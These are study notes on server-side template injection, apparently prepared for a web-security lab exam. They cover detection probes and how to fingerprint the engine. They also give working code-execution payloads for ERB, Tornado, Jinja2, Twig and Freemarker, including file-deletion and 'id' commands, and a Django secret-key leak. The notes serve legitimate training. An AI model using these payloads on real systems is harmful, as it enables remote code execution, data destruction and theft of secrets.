# Server-Side Template Injection (SSTI): Technique Notes

{% raw %}
> User input is embedded into a server-side **template** and evaluated → arbitrary code/RCE. Usual exam win: read/delete a file (`morale.txt`) or leak a secret. Workflow: **detect → identify engine → exploit** (ideally to RCE).

---

## 1. Detect
Inject template syntax and math; if it evaluates, it's SSTI:
```
${7*7}      ${{7*7}}     {{7*7}}     <%= 7*7 %>     #{7*7}     ${7*'7'}
```
`49` (or `7777777`) in the response = injectable. Test in both **plaintext** context (free text) and **code** context (your input already inside an expression, e.g. `greeting=data.username` → inject to break out).

## 2. Identify the engine (decision tree)

- `{{7*7}}`=49 and `{{7*'7'}}`=`7777777` → **Jinja2/Twig** (Python/PHP). `{{7*'7'}}`=`49` → different.
- `${7*7}` works → **Java (Freemarker/Spring)** or Ruby ERB-like.
- `<%= 7*7 %>` → **Ruby ERB**.
- `#{7*7}` → **Ruby (slim/others)**.
- Submit invalid syntax and read the **error/stack trace** — it names the engine. Use PortSwigger's decision tree.

## 3. Exploit by engine (payloads)
**ERB (Ruby)**:
```erb
<%= system("rm /home/carlos/morale.txt") %>
<%= `id` %>
```
**Tornado (Python)**:
```
{% import os %}{{ os.system('rm /home/carlos/morale.txt') }}
```
**Jinja2 (Python)** — via object chain:
```
{{ self.__init__.__globals__.__builtins__.import('os').popen('id').read() }}
{% for x in ().__class__.__base__.__subclasses__() %}...{% endfor %}
{{ config.__class__.__init__.__globals__['os'].popen('rm /home/carlos/morale.txt').read() }}
```
**Twig (PHP)**:
```
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("rm /home/carlos/morale.txt") }}
```
**Freemarker (Java)**:
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("rm /home/carlos/morale.txt") }
```
**Handlebars (Node)** — documented exploit for a "JS, unknown engine" lab (push a child_process require via the compiler).
**Django (Python templates)** — limited; use for **info disclosure**: `{{ settings.SECRET_KEY }}`.

## 4. "Unknown language, documented exploit"
When you identify an engine you don't know, read its **docs** for the feature that runs code (built-in `exec`/`system`/`new()`), and the PortSwigger reference page. Many practitioner labs are literally "find the documented RCE for engine X".

## 5. Info disclosure via user-supplied objects
If you can reference framework objects (e.g. Django `settings`), leak secrets instead of RCE:
```
{{ settings.SECRET_KEY }}
```

## 6. Exam one-liners
```
${7*7} {{7*7}} <%=7*7%> #{7*7}                 → detect + fingerprint
error message / stack trace                      → identify engine
<%= system("rm ...morale.txt") %>               → ERB
{% import os %}{{os.system(...)}}                → Tornado
{{config.__class__.__init__.__globals__['os'].popen(...)}}  → Jinja2
<#assign ex="...Execute"?new()>${ex("...")}      → Freemarker
{{settings.SECRET_KEY}}                           → Django info disclosure
```

## 7. Prevention
Don't let users supply templates; use a logic-less/sandboxed engine; pass user data as template **data**, never concatenate into template source.
{% endraw %}
